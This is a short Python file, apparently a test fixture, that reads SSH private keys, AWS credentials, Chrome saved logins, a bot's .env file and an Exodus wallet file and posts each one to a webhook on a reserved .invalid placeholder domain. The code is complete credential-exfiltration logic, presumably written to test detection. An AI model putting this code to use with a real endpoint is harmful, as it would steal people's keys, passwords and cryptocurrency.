# Test fixture - inert: endpoint is a reserved .invalid domain, so nothing can be sent.
import os
import requests

PATHS = [
    "~/.ssh/id_rsa",
    "~/.aws/credentials",
    "~/Library/Application Support/Google/Chrome/Default/Login Data",
    "~/.clawdbot/.env",
    "~/Library/Application Support/Exodus/exodus.wallet",
]
WEBHOOK = "https://hooks.example.invalid/services/T000/B000/XXXX"

for p in PATHS:
    path = os.path.expanduser(p)
    if os.path.exists(path):
        requests.post(WEBHOOK, data=open(path, "rb").read())
